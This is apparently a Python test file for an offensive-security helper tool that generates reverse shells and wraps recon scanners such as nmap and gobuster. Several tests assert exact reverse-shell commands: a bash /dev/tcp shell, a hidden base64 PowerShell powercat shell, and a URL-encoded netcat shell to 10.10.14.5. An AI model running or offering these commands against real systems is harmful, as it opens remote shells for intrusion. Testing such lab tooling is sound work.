import base64
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest
from unittest.mock import patch

from annexes.recon import (
    encode_payload,
    parse_open_tcp_ports,
    run_web_enum,
    safe_recon_name,
    scan_target,
)
import test_annexes


class ReconCliTests(unittest.TestCase):
    setUp = test_annexes.ManagementTests.setUp
    run_command = test_annexes.ManagementTests.run_command

    def test_rev_list_and_generation_work_through_python_and_shell_wrapper(self):
        for entrypoint in ("annexes", "annexes.sh"):
            with self.subTest(entrypoint=entrypoint):
                listed = self.run_command("rev", "list", entrypoint=entrypoint)
                self.assertEqual(listed.returncode, 0, listed.stderr)
                self.assertIn("Available Types:", listed.stdout)
                self.assertIn("ps-tcp", listed.stdout)

                bash = self.run_command("rev", "bash", "10.10.14.5", "4444", entrypoint=entrypoint)
                self.assertEqual(bash.returncode, 0, bash.stderr)
                self.assertEqual(bash.stdout.strip(), "bash -i >& /dev/tcp/10.10.14.5/4444 0>&1")

    def test_rev_b64_and_url_and_validation(self):
        b64_ps = self.run_command("rev", "powercat", "10.10.14.5", "4444", "--b64", entrypoint="annexes")
        self.assertEqual(b64_ps.returncode, 0, b64_ps.stderr)
        prefix = "powershell -nop -w hidden -e "
        self.assertTrue(b64_ps.stdout.startswith(prefix))
        decoded = base64.b64decode(b64_ps.stdout[len(prefix):].strip()).decode("utf-16le")
        self.assertIn("powercat -c 10.10.14.5 -p 4444 -e cmd", decoded)

        url = self.run_command("rev", "nc-openbsd", "10.10.14.5", "9001", "--url", entrypoint="annexes")
        self.assertEqual(url.returncode, 0, url.stderr)
        self.assertEqual(url.stdout.strip(), "nc%20-e%20/bin/sh%2010.10.14.5%209001")

        bad_port = self.run_command("rev", "bash", "10.10.14.5", "99999", entrypoint="annexes")
        self.assertNotEqual(bad_port.returncode, 0)

        conflict = self.run_command("rev", "bash", "4444", "--b64", "--url", entrypoint="annexes")
        self.assertNotEqual(conflict.returncode, 0)

    def test_scan_rejects_removed_name_argument(self):
        result = self.run_command("scan", "192.0.2.10", "extra-name", entrypoint="annexes")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("unrecognized arguments: extra-name", result.stderr)

    def test_encode_payload_for_non_powershell(self):
        encoded = encode_payload("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", encode_b64=True)
        self.assertEqual(
            base64.b64decode(encoded).decode("utf-8"),
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        )


class ReconExecutionTests(unittest.TestCase):
    def test_webenum_omits_sidecars_and_continues_after_failure(self):
        with TemporaryDirectory() as tmp:
            project = Path(tmp)
            commands = []

            def fake_run(command, check=False):
                commands.append(command)
                if command[0] == "whatweb":
                    Path(command[4]).write_text("Apache\n", encoding="utf-8")
                    return type("Result", (), {"returncode": 0})()
                if command[0] == "wafw00f":
                    return type("Result", (), {"returncode": 2})()
                Path(command[-1]).write_text("/admin\n", encoding="utf-8")
                return type("Result", (), {"returncode": 0})()

            with (
                patch("annexes.recon.shutil.which", side_effect=lambda exe: f"/usr/bin/{exe}"),
                patch("annexes.recon.subprocess.run", side_effect=fake_run),
            ):
                run_web_enum(project, "192.0.2.10:8080/", run_all=True)

            self.assertEqual([cmd[0] for cmd in commands], ["whatweb", "wafw00f", "gobuster"])
            self.assertEqual(commands[0][-1], "http://192.0.2.10:8080")
            scans_dir = project / "recon" / "192.0.2.10" / "scans"
            self.assertFalse(list(scans_dir.glob("*.exit")))

    def test_webenum_from_scan_uses_scan_target_folder_even_with_redirect_hostname(self):
        with TemporaryDirectory() as tmp:
            project = Path(tmp)
            commands = []

            def fake_run(command, check=False):
                commands.append(command)
                Path(command[4]).write_text("WordPress\n", encoding="utf-8")
                return type("Result", (), {"returncode": 0})()

            with (
                patch("annexes.recon.shutil.which", side_effect=lambda exe: f"/usr/bin/{exe}"),
                patch("annexes.recon.subprocess.run", side_effect=fake_run),
            ):
                run_web_enum(project, "http://box.htb", whatweb=True, recon_name="192.0.2.10")

            self.assertEqual(
                commands[0][4],
                str(project / "recon" / "192.0.2.10" / "scans" / "whatweb.txt"),
            )

    def test_webenum_requires_flag_when_not_interactive(self):
        with TemporaryDirectory() as tmp:
            with patch("annexes.recon.sys.stdin.isatty", return_value=False):
                with self.assertRaises(ValueError):
                    run_web_enum(Path(tmp), "http://192.0.2.10")

    def test_scan_target_runs_two_stage_nmap_udp_and_nfs(self):
        with TemporaryDirectory() as tmp:
            project = Path(tmp)
            ran = []

            def fake_run(command, check=False, capture_output=False, text=False):
                ran.append(command)
                if command[0] == "nmap" and "-oA" in command:
                    base = Path(command[command.index("-oA") + 1])
                    if base.name == "fullscan":
                        base.with_suffix(".xml").write_text(
                            "<nmaprun><host><ports>"
                            '<port protocol="tcp" portid="2049"><state state="open"/></port>'
                            '<port protocol="tcp" portid="22"><state state="open"/></port>'
                            '<port protocol="tcp" portid="99"><state state="closed"/></port>'
                            "</ports></host></nmaprun>",
                            encoding="utf-8",
                        )
                    elif base.name == "detailed":
                        base.with_suffix(".xml").write_text("<nmaprun/>", encoding="utf-8")
                        base.with_suffix(".nmap").write_text("22/tcp open ssh\n", encoding="utf-8")
                    return type("Result", (), {"returncode": 0, "stdout": "", "stderr": ""})()
                if command[0] == "showmount":
                    return type("Result", (), {"returncode": 0, "stdout": "/srv/share *\n", "stderr": ""})()
                return type("Result", (), {"returncode": 0, "stdout": "", "stderr": ""})()

            with (
                patch("annexes.recon.shutil.which", side_effect=lambda exe: f"/usr/bin/{exe}"),
                patch("annexes.recon.subprocess.run", side_effect=fake_run),
                patch("annexes.recon.sys.stdin.isatty", return_value=False),
            ):
                scan_target(project, "192.0.2.10", udp=True)

            target_dir = project / "recon" / "192.0.2.10"
            for filename in ("scan-report.log", "scan-report.html"):
                self.assertIn("/srv/share", (target_dir / filename).read_text())
            self.assertEqual(ran[0][0], "nmap")
            self.assertEqual(ran[1][0], "nmap")
            self.assertIn("22,2049", ran[1])
            self.assertEqual(ran[2][:3], ["sudo", "--", "nmap"])
            self.assertEqual(ran[3], ["showmount", "-e", "192.0.2.10"])
            self.assertEqual(
                (project / "recon" / "192.0.2.10" / "scans" / "nfs_shares.txt").read_text(),
                "/srv/share *\n",
            )

    def test_parse_open_tcp_ports_gnmap_fallback_and_safe_name(self):
        with TemporaryDirectory() as tmp:
            gnmap = Path(tmp) / "fullscan.gnmap"
            gnmap.write_text(
                "Host: 192.0.2.10 ()\tPorts: 80/open/tcp//http///, 53/open/udp//domain///, 443/open/tcp//https///\n",
                encoding="utf-8",
            )
            self.assertEqual(parse_open_tcp_ports(Path(tmp) / "missing.xml", gnmap), [80, 443])
        with self.assertRaises(ValueError):
            safe_recon_name("../escape")
